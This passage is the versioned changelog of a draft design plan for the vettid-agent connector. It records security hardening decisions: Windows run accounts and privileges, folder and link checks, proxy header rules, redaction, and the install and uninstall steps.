---
title: AGENT-PLAN
status: draft
version: 0.1.58
date: 2027-01-02
changelog:
  - 0.1.58: 2027-01-02 (card GC #40360, the owner's approval GC #40381;
    from the domain lab run of vettid/vettid-agent#206). A5.5, the member
    checks: three things they don't see, written down: logon hours, a
    clock a few minutes fast, and a service under the member's account,
    a residual accepted here. "Not shown yet: a real domain" replaced by
    what the run of 2027-01-01 showed and what it didn't.
  - 0.1.57: erratum, 2026-12-28 (card GC #36400; as
    vettid/vettid-agent#212, #215 and #216 built it).
    §11 (and a mark in §4.1): the texts of an uninstall that met another
    account under a run account's name, and when its note on the hidden
    accounts is said;
    when two endings of install's undo and deny step are said; the text
    of `share` when the service's answer can't be read; the two refusals
    by account under `not_allowed`, which the code already shows.
    `config_refused` (A3.10a (7), §11) is withdrawn: it was never built.
  - 0.1.56: erratum, 2026-12-28 (card GC #35991; the owner's b, GC
    #36358; as vettid/vettid-agent#214 builds it). A5.5: install
    records each run account's SID as it makes it; uninstall leaves as
    it is, and names, an account the record does not vouch for, and
    removes the rest, so an account left keeps nothing else; a run
    account is deleted before its rights and deny entries come off by
    its SID; a run account gone by its name is cleaned up by its SID;
    install refuses while an account has a run account's name; upgrade
    and repair refuse a record that is not whole, with no migration;
    exit status 3; the limits. §11: the texts, for the owner.
  - 0.1.55: erratum, 2026-12-28 (card GC #29550; as
    vettid/vettid-agent#124 and #211 build it, and their blind reviews).
    §4.9 "Redaction": a value that is not UTF-8, or that holds U+FFFD:
    which forms are looked for, how a run's output is read, and what is
    not found. Built on Windows; the same goes for Linux when its runs
    return their output.
  - 0.1.54: erratum, 2026-12-28 (card GC #28892; as
    vettid/vettid-agent#209 builds it, and its blind reviews). A5.5,
    uninstall: the run accounts' SIDs are looked up once and used
    throughout; a change while it runs stops it. §11: its texts at a
    stop say only what is known.
  - 0.1.53: erratum, 2026-12-27 (card GC #35831; as
    vettid/vettid-agent#208 builds it, and its blind reviews). A5.5, the
    member checks: a refused right given to a Microsoft account's SID
    counts, without reading whose it is; Local account and this
    computer's None don't count for a domain account, which is in
    neither; the order of the reasons. §11: a text of its own where
    Administrators holds a group many accounts are in.
  - 0.1.52: erratum, 2026-12-27 (card GC #35704; as
    vettid/vettid-agent#207 builds it, and its blind reviews). A5.5, the
    member checks: a member of Hyper-V Administrators or docker-users is
    refused; more sign-in groups; an upgrade first asks whether a domain
    controller answers, before it stops anything; a check service already
    marked for deletion is not waited for again. §11: the text for the
    two groups, and texts of their own for a refused upgrade or repair.
  - 0.1.51: erratum, 2026-12-27 (card GC #27776; owner's b, GC #27772,
    the texts GC #35507 and #35680; as vettid/vettid-agent#204 builds
    it). A5.5, the member checks: a domain account is no longer refused
    for being one: it is checked by a token the domain builds for it, in
    a check service that runs as SYSTEM for a moment. An Entra ID account
    stays refused. A local group that holds a refused privilege, with a
    sign-in group in it, counts for every member. What the check does not
    see. §11: the texts. Not offered to members before a run on a
    domain-joined computer.
  - 0.1.50: erratum, 2026-12-26, with AGENT-SEPARATE-ACCOUNT 0.1.23 (card
    GC #24510). §4.9 and A3.10c: a working folder holding only links: the
    measurement is given there, the refusal in the meantime ends when the
    code that holds links merges, and that code's PR has to show the
    list "Still to show" of its §3 (c).
  - 0.1.49: erratum, 2026-12-26 (card GC #15815; as
    vettid/vettid-agent#187, #188, #189, #192 and #199 built it, and
    their blind reviews). §4.9 "Git transfers" and the tool's row in
    §4.1: built, and **off** in every build until the switch-on. One job
    per git command, one after another in one lease of the slot, under
    one time limit; `LC_ALL`, `TMPDIR` and `fetch.unpackLimit=1`; git
    found through the operator's run path; the folders granted for each
    command, and the runners' read-attributes entries on `runs`; the
    bundle's way by reference, its limits, and the fetched bundle's
    folder and cleanup; `bundle_missing` and `bundle_not_sent`; an end
    that can't be confirmed; kept transfers; a lost pairing; a canceled
    push; the size watch's bounds. git's standard error is no longer
    answered. §4.7: git transfers beside the proxy. "The run's own
    directory": the runners' read-attributes entry is the one exception
    to "never the runner's SID", with AGENT-SEPARATE-ACCOUNT 0.1.22.
  - 0.1.48: erratum, 2026-12-25 (cards GC #15815, #33511; the first run of
    the installation check on Git for Windows as installed). §4.9 "Which
    git": five entries the installer leaves under `etc` with the
    installing account as owner are passed by, never opened; §4.9 records
    the builds examined and what was measured. Everything else stays as strict. A3.10e: tests
    for it. A5.5a: two choices of the build written down, with tests
    (the folders Windows itself needs are refused; the elevated `share`
    command's backup and restore privileges on one thread).
  - 0.1.47: draft, 2026-12-25, with VAULT-MESSAGING 0.101.0 and
    AGENT-SEPARATE-ACCOUNT 0.1.21 (card GC #15815; owner's answer a of
    2026-12-25, GC #34208, narrowing Q8 a). §4.9 "Git transfers": a fetch
    or a push in a repository of the service's own, the commits passed as
    a bundle, the secret only in git's environment for the exact URL and
    only for the commands that talk to the server, `user` from the
    vault's answer, the whole installation checked before the vault is
    asked, the push's checks in order (the bundle read with the `file`
    transport for that step only), `up_to_date`, `rejected`,
    `maybe_pushed`, limits, no cache, what doesn't work; measured on
    Windows with these settings, a whole push and fetch. §4.2: the tool
    `leash.git_transfer`. §6: A3.10e rewritten as git transfers, with its
    tests and the condition for switching it on; §7.1: AV13; "What blocks
    what". Hardened profiles and pinned control files are not built.
  - 0.1.46: 2026-12-25, erratum with AGENT-SEPARATE-ACCOUNT 0.1.20
    and VAULT-MESSAGING 0.100.31 (card #15814; vettid/vettid-agent#181 built the check on the
    launcher's report; the rest is A5.5a part 3b), Windows only: §4.9
    "The directory", a run in a member folder. (1) The final path is
    compared with the entry and with the shared folder with case kept.
    (2) The catalog is read for that run before the vault is asked, and
    the entry in the vault's answer decides (VAULT-MESSAGING 0.100.31).
    (3) The share is judged before the member is asked
    and again once the slot is armed. (4) What a read-only run checks,
    and when. §11: four NEW texts ("Folder check failed", "Shared folders
    not readable", "Folder not openable", "Folder name differs in
    capitals"), and the approved read-only text changes: it names the
    shared folder, which can be the item's, one above it or one inside
    it.
  - 0.1.45: 2026-12-21, erratum (the owner's decisions, GC #32021,
    #32041, #32067, #32069, #32095, #32212, #32319, #32514 and #32582; as
    vettid/vettid-agent#173 builds it; its blind review): §4.9 Proxy.
    A hold, a daily check due or a suspension voids every proxy
    approval not yet used. It is kept by voiding every call
    admitted before the change (a late suspended set included), every
    unused call after a resume, a clock jump or a silence, by a
    fresh `leash.grant.list` and then a `vault.status` before opening,
    and by an elapsed-time bound on a clock that counts sleep. The
    limits the owner accepted (GC #32041, #32067, #32095, #32212; a
    whole hold, or a whole suspension and resume, that the connector
    never saw) are at most 66 minutes after the approval; a change that
    starts after these checks answered, before the opening, may let it
    open; the minute watch closes it if the hold or due check is still
    on at its next look, and the suspended set closes it when it
    arrives (GC #32319). A whole hold and owner check inside the checks
    themselves (at most 30 s) is accepted too (GC #32514), and so is a
    whole suspension and resume there, closed when the late set
    arrives (GC #32582).
  - 0.1.44: 2026-12-21, erratum (as vettid/vettid-agent#171 built; its
    blind review): §4.9 Proxy. A run of overlapping occurrences longer
    than 64 KiB cuts the answer, on its length alone, whatever the read
    sizes; a binding whose longest form (the whole field's included)
    is over 64 KiB opens no proxy;
    "exactly what redacting the whole body would give" said of an
    answer that completes; A3.9's tests.
  - 0.1.43: 2026-12-21, erratum (as vettid/vettid-agent#169 built; its
    blind review and that of vettid/vettid.org#801): §4.9 Proxy. The
    request target's characters (RFC 3986's path and query, `[` and `]`
    also in the query; the lead's call), else 400; a final status
    outside 100–599 refused; a response header whose name holds a form
    of the four redacted texts dropped; those texts stated; a run of
    overlapping occurrences held whole by the window, so its output
    equals whole-body redaction (as vettid/vettid-agent#170 fixed), and
    a run too long to hold cuts the answer; the case-folded header-name
    echo stated; an `Accept-Encoding` binding opens no
    proxy; the library's plain 400 for a space, a control or a
    malformed path escape, and the proxy's own 505 for HTTP/1.2 to 1.9;
    the order of the `response_unreadable` rules in its row; A3.9's
    tests.
  - 0.1.42: 2026-12-20, erratum (card GC #31670; the owner's choice (a),
    GC #31665; the blind review of vettid/vettid-agent#169 and of this
    erratum): §4.9 Proxy. Request header names of `[A-Za-z0-9-]` only;
    Range, If-Range, Referer, Cookie, Forwarded, X-Forwarded-*, the
    route and method-override headers, Accept-Charset and the digest
    requests dropped; framing and trailers refused; methods limited;
    206, byteranges and bytes Content-Range answers refused (other units
    pass); answers in other declared charsets or with a UTF-16/32
    byte-order mark refused; the response-head limit, the limits on the
    agent's side and the order of checks; one rule for Location; 1xx,
    trailers, the reason phrase and digests never passed back; a cut
    answer discards the held bytes; expiry at the first of the timer and
    the time of day, checked each minute; a fragment refused; a request
    in flight when the proxy closes gets 503; HTTP/1.1 only to the host,
    an answer in any other version refused; the host's `Content-Length`
    never passed; the library's own 400, 417, 431, 501 and 505; the
    close_notify, echo-test, length and clock-skew limits; the common
    charset aliases of the four allowed, and a `Content-Type` that does
    not parse or carries a `charset*` parameter refused; a table of the
    proxy's answers; "The limit, said plainly" rewritten; A3.9's tests;
    §11 "Proxy in Approvals" wording bound to the limit.
  - 0.1.41: 2026-12-20, erratum with AGENT-SEPARATE-ACCOUNT 0.1.19
    (owner, GC #31516): A3.10b and A5.6 point to the one log event
    that may also carry a run's request id, slot and process count.
  - 0.1.40: 2026-12-19, erratum with AGENT-SEPARATE-ACCOUNT 0.1.18, from
    what vettid/vettid-agent#144 (A3.8b part 4b-2, Windows) built: §4.9,
    kept run answers are read only by a caller with the same token user
    SID, and the service's vault link outlives the stub while runs keep
    something, and closes at any pair or forget that takes its place
    (AGENT-SEPARATE-ACCOUNT §5); §4.6, the service reaches the vault over
    that link; §11, the pending run's text also names a pair or forget
    and the vault connection ending. Open for part 4b-3: a run answered
    within the tool call ends with the call, and a member found to hold
    Administrators closes a kept link (the lead's call, GC #30567). A
    build from main starts a referred run approved after its call ended;
    the release guard keeps any release from carrying it. No decision
    changes.
  - 0.1.39: 2026-12-18, erratum (the lead's, as vettid-agent#135 and
    #137 built; the `run_failed` answer is the lead's ruling, GC
    #30131). §4.9, on Windows: a run's limit counts from the program's
    resume, not from the run's setup; a `stdin` write still blocked at
    the limit, or at a service stop, is cut and the run answered
    `run_failed`, not `timed_out` (delivery of the value is never
    confirmed); the secret file's overwrite and the run folders'
    cleanup are attempts, and a slot whose cleanup fails stays out of
    use. On every platform: the secret file's overwrite is best effort
    (SSDs, copy-on-write file systems, snapshots, backups and the file
    system's log may keep earlier copies), as this plan already says of
    the TPM state file (§4.2).
  - 0.1.38: 2026-12-17, erratum with AGENT-LINUX-RUNTIME 0.1.6. A5.6:
    the uninstaller on Linux takes the lock, stops the service, ends the
    runners' processes, sweeps, then runs the elevated `forget`'s steps,
    and overwrites and removes the credential itself on any failed seal
    (the lead's choices; AGENT-LINUX-RUNTIME §13). **Only this is the
    owner's a, GC #29750** (replacing the lead's "like Windows", GC
    #29197, and "Linux to be decided"): a failed `state-wipe` stops it
    before anything else is removed (GC #29750: "stop, remove nothing,
    say why (the key is already replaced)"; the lead's exceptions before
    that stop are the sweeper and removing the credential when its seal
    failed); a state folder left non-empty after a good wipe keeps the
    connector's account and group and is named for removal by hand (the
    lead's choice); Linux has no `--keys-overwrite`. Nothing of it is
    built yet (A5.6 part 5).
  - 0.1.37: 2026-12-16, erratum with AGENT-SEPARATE-ACCOUNT 0.1.15, from
    what vettid/vettid-agent#117 (A5.5 part 9) measured on windows-2025
    CI and built, merged on the owner's go (GC #29075). A3.10b and A5.5:
    a missing `SeAssignPrimaryTokenPrivilege` grant makes `StartService`
    fail with 1297, not 1314, and the CI test observed no event 7000, so `status`
    names it from the stub's own start, not the Event Log; 1297 is any
    unmet required privilege, so the text names the right as most
    likely, or `SeChangeNotifyPrivilege` as the next to check when the
    grant is held; `install --repair` gives the grant back.
  - 0.1.36: 2026-12-15, erratum with AGENT-SEPARATE-ACCOUNT 0.1.14, from
    what vettid/vettid-agent#114 (A5.5 part 7, `install --upgrade`)
    built, merged on the owner's go (GC #28089). A5.5: the upgrade's
    order as built (checks, the persisted hold file `upgrading`, stop
    and sweep, the `.new`/`.old` swap, read-back, first start, a new
    pair on both runners, the hand-over, the hold removed last), each
    failure outcome and what it leaves, the inherited hold, the
    service's reading of the hold, uninstall's and install's side, and
    the open Lows as part 7b. A new password pair on every upgrade (the
    lead's call a1) replaces 0.1.32's rule that an upgrade sets a pair only when none is stored;
    the service clears its hold only on a stored pair and its own check
    (b1); the run accounts' SIDs are recorded where only administrators
    can write (c). §11: the upgrade's texts, as built (listed in the
    merge ask, GC #28042, merged on the owner's go #28089).
  - 0.1.35: 2026-12-15, erratum from what vettid/vettid-agent#113 (A5.5
    part 6, the uninstaller) built, merged on the owner's go (GC
    #27968). A5.5: the uninstall order as built; the keys are deleted
    by the service's forget, and if it can't, uninstall stops and
    removes nothing, unless `--keys-overwrite` (the lead's call c, GC
    #27920); a rerun resumes; the profile measurement. §11: the
    uninstall texts approved by the owner (GC #27968). The older
    "after overwriting the state file" passages are marked; the note's
    Uninstall bullet changes with AGENT-SEPARATE-ACCOUNT 0.1.13.
  - 0.1.34: 2026-12-14, erratum with AGENT-SEPARATE-ACCOUNT 0.1.12, from
    what vettid/vettid-agent#112 built. §11: the two #111 texts (the run
    accounts line, a service left running) approved by the owner (GC
    #27770); A5.5 part 5's three texts approved (GC #27864). The
    scheduled-task deny as built is in the note's §3 (0.1.12); A3.10c's
    row now says which checks read what.
  - 0.1.33: 2026-12-14, erratum; no new rule. §11: the Windows install's
    texts for a failed runner hand-over (held, unknown, the status hint,
    and the note for a lost answer found stored), as
    vettid/vettid-agent#111 built them, approved by the owner (GC
    #27725, #27726). The A5.5 row's "owed" note now points to them. Two more #111
    texts (the run accounts line, the note for a service left running)
    are recorded as owed.
  - 0.1.32: 2026-12-14, erratum from what vettid/vettid-agent#110 built
    and the owner's decisions on it. (1) §11: the Windows install texts
    are approved by the owner with the lead's two changes (GC #27517,
    #27519): "the reason in parentheses", and a transient error on a
    healthy shared folder is "could not be installed", both in part 4.
    The not-elevated text is as built, and the install's own texts and
    the stub's pair refusals are recorded. (2) A5.5: each pairing's
    service creates its own state folder under `%ProgramData%\VettID\agent`,
    as built (owner decision a, GC #27376, #27482); a compromised
    service can block another pairing's install or first start and
    can't read another pairing's state. (3) A5.5 part 4, the lead's
    call (GC #27521): when the runner hand-over fails after the
    service's first start, the install is kept and says so; a refused
    or undelivered hand-over leaves runs held, and one whose answer was
    lost is checked against the password store or reported as unknown.
    An upgrade on a held install redoes the hand-over before its
    restart. (4) A5.5, the lead's call for parts 4 to 7: every elevated
    command that opens `agent\<n>` first checks it is that pairing's
    service's own folder and not a link. Until the Start menu shortcut
    is built, `pair` and `forget` start from an elevated prompt by the
    administrator-only path the install prints. A3.10b: the member
    administrator's elevated `forget` is built (#110).
  - 0.1.31: 2026-12-13, erratum with AGENT-SEPARATE-ACCOUNT 0.1.11, from
    what vettid/vettid-agent#103, #105, #106 and #107 built. (1) §4.9
    and A3.10d: the "not measured" note on a mount point at `work\out`
    is replaced by the measurement. (2) A3.8b: the copy-back's
    destination in one order (the request's string checked as text by
    the vault, checked again against the binding by the service at
    copy-back before any file is made, then passed as is to the stub's
    write, which verifies it); a folder-mounted volume refused as a
    link; the two errors told by fixed notices.
    (3) A5.5: the member checks and the service's elevation re-check
    as built: a local standard account only (owner decision a, GC
    #27162), and, each marked as chosen and not in the spec before, a
    domain controller refused, User Account Control judged in force
    (configured and running), well-known, RID 513 and service entries
    in Administrators refused, refused privileges, the installer's full
    elevated token, and `pair` refused to a member that holds
    Administrators (GC #27222); its elevated `forget` still works, as
    A3.10b says (the owner, GC #27295, a, keeping GC #15862 a).
    (4) §11: the texts as built for the new refusals, NEW, for the
    owner's approval, and the owed ones.
  - 0.1.30: 2026-12-09, erratum with AGENT-SEPARATE-ACCOUNT 0.1.10
    (the lead's call, from what vettid/vettid-agent#92 built): A3.10c,
    `key/` is made with `NtCreateFile` and `FILE_CREATE` relative to
    the service's held handle on the slot's folder, not
    `CreateDirectory`, and the `key/` entry removal opens it with
    `FILE_OPEN_REPARSE_POINT` and without backup semantics; every open
    the service makes of a slot's run folders is that way. No change of
    what is allowed.
  - 0.1.29: 2026-12-09, erratum with AGENT-SEPARATE-ACCOUNT 0.1.9 (the
    lead's call, from vettid/vettid-agent#90's measurements): A3.10c,
    the launcher-gone check (note §2 step 9) closes the server ends of
    the report pipe and, while open, the secret pipe with the
    launcher handles (not the program's standard input or output),
    and reads the same creation time again every 10 ms for up to 2 s
    before refusing as "the lock"; what proves the launcher gone is
    unchanged, and either proof within the 2 s passes; a proof seen
    only after the 2 s refuses; an unreadable creation time or any
    other failed open refuses at once.
  - 0.1.28: 2026-12-08, erratum with AGENT-SEPARATE-ACCOUNT 0.1.8 (owner
    decision, GC #24510): §4.9, a working folder holding only links
    holds a link as itself (measured classes, after the measured
    erratum) or refuses; only an empty or unlistable folder runs
    unheld; OneDrive unchanged (measured first, then the owner). The
    A3.10c test row and its failure lists (the kind refusal at check
    (1) as "the resume"); §11 "Working folder not openable" and
    "Working folder in use" shown-when updated; no new text.
  - 0.1.27: 2026-12-08, erratum with AGENT-SEPARATE-ACCOUNT 0.1.7,
    the lead's call and owner decisions a and b (GC #24013, #24113),
    for the owner's approval (the blind reviews of
    vettid/vettid-agent#87 and of vettid/vettid.org#729; measured in
    vettid/vettid-agent#88). §4.9: on Windows the launcher duplicates
    its held `cwd` handle into the suspended program before it exits,
    so the folder is held until the program has started; the
    launcher's own hold ended at its exit. An empty folder turned into
    a junction in place, before the start or during the run, is not
    stopped by that, so the service checks the folder through the held
    handle before the resume, the program's working folder after it,
    ending the run on a mismatch, and the folder again at the run's
    end. The prevention (owner decision a, GC #24192; measured in
    vettid/vettid-agent#89): the launcher holds one entry inside `cwd`,
    kept by the service to the run's end, so the folder cannot be
    emptied and so cannot become a junction; a folder with nothing to
    hold keeps the checks and the stated residual. A folder above `cwd` the runner may not open is passed
    over (chosen). §11: the new checks' step names, and two new texts
    (owner approval GC #24165): a program stopped just after it started,
    and a working folder changed into a link during the run; and
    "Working folder in use" (owner decision a, GC #24215) for a folder
    whose every entry is held open by someone else, which refuses the
    run; and "Working folder not openable" (owner decision a, GC
    #24385): a folder with entries none of which can be held is refused
    either way, never run unheld. A3.10c: the program's process list with the service's 0x101051,
    the duplicate and the checks in the order, and their tests.
    VAULT-MESSAGING §10.11's "nothing can be swapped between the check
    and the use" holds on POSIX, and on Windows with an entry held; its
    erratum follows.
  - 0.1.26: 2026-12-02, erratum with AGENT-SEPARATE-ACCOUNT 0.1.6 (the
    owner's b on Ground Control #21814 and #21903; a on #21985, #22106
    and #22151; a on #22326, the launch path; a on #22341, the
    privilege; a on #22440, the runners' console deny; a on #22441,
    the 1385 wording; wbl on #23526, the run folders' and ssh keys'
    lists; measured by vettid/vettid-agent#77, this path at 1edfce7,
    GC #22418, and rounds 5b to 5g, #22492, #22556, #22597, #23134,
    #23209). **A3.10c:** the job as the boundary and a
    per-run logon lock, in place of "every process with the runner's
    SID is gone; then its scheduled tasks, Run keys and
    `C:\Users\Public` files are removed". Runs start by `LogonUser`
    (`LOGON32_LOGON_BATCH`) and `CreateProcessAsUser` by the service:
    the logon SID read from the token it holds, the token's default
    list set by the service (no runner SID; the logon SID kept, since
    a launcher without it does not start, round 5d), the run folders granted, `secret/` excepted, the report and
    secret pipes made with protected lists naming the logon SID, a
    run refused while the runner's hive is loaded, a durable
    "launcher being created" record that gets the launcher's id and
    creation time, the launcher created suspended with its process
    and first-thread lists given at creation (with the logon SID) and
    in its job from creation (`PROC_THREAD_ATTRIBUTE_JOB_LIST`,
    measured), the record cleared only once it is confirmed in its job
    or after a confirmed end, resumed with a count of 1; the launcher locks
    its token, builds the program's restricted token (CONSOLE LOGON
    deny-only, LOCAL kept, the lead's call), sets its default and own
    lists, starts the program suspended with its lists given at
    creation, reads its token list back, reports and exits; the
    service requires exit code 0 (forgeable only by SYSTEM, the
    service or an administrator with `SeDebugPrivilege`), **closes
    every handle it holds to the launcher and confirms it gone before
    the program's resume, failing closed** (the lead's design, #22558;
    measured, round 5e), matches the
    SID, checks the job, thread and image, grants the secret last by
    its way, and resumes. Measured on this path: no open of the
    launcher's process or threads by an earlier logon at any time (0
    of 10 threads, against 6 of 6 on the seclogon path), `THREAD_RESUME`
    on the program's first thread refused; the program's query-limited
    open is still given under its probe default list (round 5b item
    22). The launcher's process, first thread and token are owned by
    the runner (measured, round 5b item 26), so the `OWNER RIGHTS`
    entries apply. The per-run desktop and station entry grant the
    run's logon SID (measured, item 25). The residual is stated plainly
    (shared folders; the runner's hive loaded by another logon; the
    program's query-limited open; what the run locks with an explicit
    list under wbl, the ssh key included; a leaked password's batch
    logon or task reaching nothing else of a run's) with the ways out
    and their status (seclogon-era measurements labeled by commit, to
    be repeated); a crash during the launcher's create leaves it in
    its kill-on-close job, and the restarted service still ends a
    recorded launcher, else the elevated sweep does. The seclogon path's two windows,
    as-created-descriptor SID source and launcher self-locks are
    replaced. The runners get `SeBatchLogonRight` (the lead's call) and
    are denied console, RDP and network logon (#22440 a); the hive is
    not loaded by a run (`HKCU` writes refused, rounds 5c and 5d). The
    folder lists under wbl (#23526: git, node, Python and `ssh -i` with
    the runner-owned key file the launcher writes work), cleanup that never follows a
    reparse point, the Python private-folder limit (where the member
    learns these owed), task denies and the per-run temporary folder are kept.
    The elevated sweep: `SeDebugPrivilege`, live jobs and creation
    records from the service, owner then token user, `IsProcessInJob`
    before ending, ends and reports what is outside every job, holds
    slots only for what it cannot end or identify, the missing
    privilege's consequence named; its texts owed. Every step's
    failure maps to an existing §11 step name; no new member text.
    **A3.10b and A5.5:** the service holds `SeChangeNotifyPrivilege` and
    `SeAssignPrimaryTokenPrivilege` only, by an LSA grant at install,
    in the required-privileges list (a missing grant is documented to
    stop the start; the stub's `status` names it), allowed by the
    self-check (any other refused), enabled only around the one call,
    removed at uninstall before the service is deleted, with 0.1.19's
    reason for rejecting it restated; tests. **§11:** the "Secondary
    logon not started" text withdrawn; the sign-in text's 1385 reason
    is the owner's new wording (#22441 a), and 1058 is shown in the
    "Windows error <number>" form; the README marker names every part
    no longer true, and the README gets a "Batch" counterpart to its
    Interactive-users sentence (wording owed). **§4.2, §4.9:** the
    privilege and the launch path; outputs read relative to the held
    `work/out/` handle; the run folder's lists point at note §2.
  - 0.1.25: erratum, 2026-12-01 (the owner's a, GC #21653; card GC
    #15758, A3.10c; vettid/vettid-agent#76). **Everything beside the
    program checked.** §4.9, the separate-account
    mode's rule on Windows: the owner of a run's folder, of each folder
    above it and of the program file must be Administrators, SYSTEM or
    TrustedInstaller, with **no OWNER RIGHTS exception** (a member could
    own a folder locked by an OWNER RIGHTS entry and still plant a file
    in it). **Every file directly in the program's folder** passes the
    same check as the program, except that LOCAL SERVICE, NETWORK
    SERVICE and a single Windows service other than the connector's own
    may own it or change it (GC #21737); ALL SERVICES (`S-1-5-80-0`) and
    every pairing's connector service (`vettid-agent-*`) are refused (the
    lead's ruling, Ground Control #21816, the stricter side of #21737),
    their names read from the registry's service keys, not the service
    manager's listing, and a key that can't be read refuses every
    service SID (the lead's ruling, Ground Control #21838); the names
    are read twice and must be the same set both times (order and case
    ignored), or every service SID is refused; a link,
    junction or other reparse point there is refused, and so, outside
    the system directory, is a file there that can't be read; generic
    rights are mapped before the masks are compared;
    plain subfolders are neither checked nor
    walked, and a folder of more than 20,000 entries is refused (a limit
    chosen in A3.10c). For a program in the system directory itself the
    other files beside it are not checked one by one (the owner's a,
    GC #21760).
  - 0.1.24: erratum, 2026-11-29 (VAULT-MESSAGING §12.1; lead's choice
    a, GC #20648, card GC #17613, found in R33 AC7 on all three
    platforms). **A locked vault, the same answer everywhere.** §4.4
    and AG9: one answer deadline, the tool's 20 s wait (it was 30 s for
    `leash.check_status`). A request with no sign from the vault by
    then (no answer, no `approval.waiting`, and nothing else from the
    vault since the tool call began, its access check included)
    answers `vault_unreachable` with its
    `request_id`, still in flight, on the first call as in
    `leash.check_status`; a request the vault holds for approval, or
    one sent while the vault sends anything else, stays `pending`.
    Such a silence also makes the access session unknown, as after a
    resume, and so does a request whose copies run out with nothing
    from the vault since the last was sent: `leash.connection_info`
    shows `unknown`, and the next tool call that makes a request to the
    vault checks it with `vault.status` first, which asks nothing of
    the phone. Mail the vault sent before it locked counts as contact
    when it arrives. Neither the vault nor the relay can say "locked" (§12.1), so
    the code and the §11 text "Vault locked or unreachable" are
    unchanged. No new text.
  - 0.1.23: erratum, 2026-11-25 (VAULT-MESSAGING 0.94.1 §6.7.2). A2.5's tests gain the look-alike input cases: a tab, CR or LF, a Zs space, a Pd dash, U+2212 and each of U+00AD, U+200B, U+200E, U+200F, U+2060 and U+FEFF are removed; a non-removed non-ASCII character is refused when 8 code points remain and read as a link otherwise.
  - 0.1.22: 2026-11-24 (VAULT-MESSAGING 0.94.0 §6.7.2, RELAY-PROTOCOL
    0.14.0 §6.9.1; owner-approved card GC #17710). **The short pairing
    code.** §4.3: the phone shows an 8-character code (`XXXX-XXXX`) and
    `vettid-agent pair` takes it, or a link as before; the connector
    reads its relay's lookup salts, computes the Argon2id tags, redeems
    once, opens the blob under the code-derived key and then pairs as
    before, SAS included. It checks the relay's hourly salts (bound to
    the epoch) before deriving anything and checks memory before
    redeeming. `pair --relay <url>`, normalized to the canonical form,
    for a vault whose relay is not the environment's own. §3.1
    `internal/pairing`, §5 (the vault's `pair-code.json` vectors, to
    come), new row A2.5, §7.2 AA2, and §11: the start text changes and
    five texts are new (**NEW**, approved by the owner, GC #17983); the
    desktop's live in vettid-desktop. Not built; connector card to
    follow.
  - 0.1.21: 2026-11-22, erratum (VAULT-MESSAGING 0.93.2, ANDROID-PLAN
    0.1.138, AGENT-SEPARATE-ACCOUNT 0.1.5; owner-approved card GC
    #16477). Every change only clarifies or refuses more. §4.9 "Files
    in and out" and A3.10d: the flat-name rule for input and output
    names is VAULT-MESSAGING §10.11's (1–255 bytes, no control, Cf, Zl
    or Zp character, no `/`, `\` or `:`, not `.` or `..`, no trailing
    dot or space, and its reserved Windows names, `COM0`, `LPT0`, the
    superscript forms, `CONIN$` and `CONOUT$` included, judged up to the
    first dot with trailing spaces dropped), with duplicates judged on
    its key; the connector points at that list instead of a shorter one
    of its own. `VETTID_IN` and `VETTID_OUT` are set only for a run with
    non-empty `inputs` or an `output` (VAULT-MESSAGING 0.93.1: `inputs:
    []` is the same as none). The AA9 row's settings heading is "Folders
    for runs with this item" (ANDROID-PLAN 0.1.137). Fix round after
    the blind reviews (vettid/vettid.org#653): §4.9's redundant "no `\`
    on POSIX" in the flat-name rule is dropped (a flat name holds no `\`
    on any system); A3.10d's tests add `COM¹`, `LPT³` and `CONIN$.txt`.
  - 0.1.20: 2026-11-22 (card #16224; owner a, GC #16214 and #16258, a-a
    on #16331). On Linux a member is an administrator
    (`member_is_admin`) only when its account can become root without a
    password, or read or type the keystrokes, the password hashes or
    the kernel's memory (AGENT-LINUX-RUNTIME 0.1.1 §11); a member whose
    `sudo` asks for its password keeps its tools, and so does Ubuntu's
    first user, in `sudo` and `adm`. Fedora's first user (`wheel`) is
    refused until a rules file makes the stock package-install and
    firewall grants ask for the password (#16331 B), and a stock Ubuntu
    desktop's until the same file makes cups-pk-helper's printer setup
    ask (#16381 a). §11 gains the Linux
    texts, NEW, for the owner's approval: "Administrator member, install
    stops, Linux" (by result, with the Fedora text), "Administrator
    member, Linux", "Status, administrator check, Linux", and "README,
    sudo password". A5.6: the run helper runs `sudo` as root for the
    administrator checks, and nothing else as root. The Windows texts
    don't change. Nothing is built by it
  - 0.1.19: 2026-11-21, erratum, the owner's decision (GC #15936) and
    the facts measured by the CI probe on windows-2025
    (vettid/vettid-agent#53 at 1842446). Nothing here is built. **The
    connector's account on Windows is the virtual service account
    `NT SERVICE\vettid-agent-<n>`, always; the local-user fallback
    (`vtdc-<8 hex>`) is gone.** Measured: by default a virtual account
    holds `SeChangeNotifyPrivilege`, `SeImpersonatePrivilege`,
    `SeCreateGlobalPrivilege` and `SeIncreaseWorkingSetPrivilege`, and
    lacks `SeAssignPrimaryTokenPrivilege` and `SeIncreaseQuotaPrivilege`,
    so `CreateProcessAsUser` is refused. **Route B, chosen:** the
    service's required-privileges list is cut to
    `SeChangeNotifyPrivilege` only, with no LSA grant; measured, the
    service then starts holding only that privilege, and
    `CreateProcessAsUser` is refused (error 1314). It must hold no
    `SeImpersonatePrivilege`, `SeAssignPrimaryTokenPrivilege`,
    `SeIncreaseQuotaPrivilege` or `SeTcbPrivilege`, and the service
    checks its own token at start and refuses to run (an Event Log entry
    and `status` saying why) if it holds any privilege beyond
    `SeChangeNotifyPrivilege`. `SidType` is unrestricted. **Route A,
    rejected:** granting `SeAssignPrimaryTokenPrivilege` (and
    `SeIncreaseQuotaPrivilege`) to the service SID through LSA. It works
    (measured: `SeAssignPrimaryTokenPrivilege` alone is enough,
    `SeIncreaseQuotaPrivilege` is not needed), but that privilege alone
    is widely treated as enough to reach SYSTEM (the public
    potato-family tools), so a compromised connector could likely become
    SYSTEM; the owner would not accept that. **Runs start through the
    secondary-logon service,** `CreateProcessWithLogonW` with the
    runner's name and password. Measured from the service in session 0,
    with and without the profile: the child runs as exactly the runner
    (its SID read back) and exits 0; the run is started suspended,
    assigned to a kill-on-close job, then resumed, and closing the job
    kills it. The call starts the secondary-logon service (`seclogon`)
    on demand (measured with it stopped and set to Manual), so the
    installer does not change it; Manual is its default. Measured:
    seclogon's default access list lets the virtual account start it
    (`OpenService(SERVICE_START)` succeeded); whether the start came
    from the client's `StartService` or from a trigger start was not told
    apart. If the secondary logon service cannot be started (it is
    Disabled, as some images ship it, or a hardened access list does not
    allow the connector), runs are refused with a NEW text (§11)
    telling the member's administrator what to check, and
    `vettid-agent install` warns when it finds either. **The
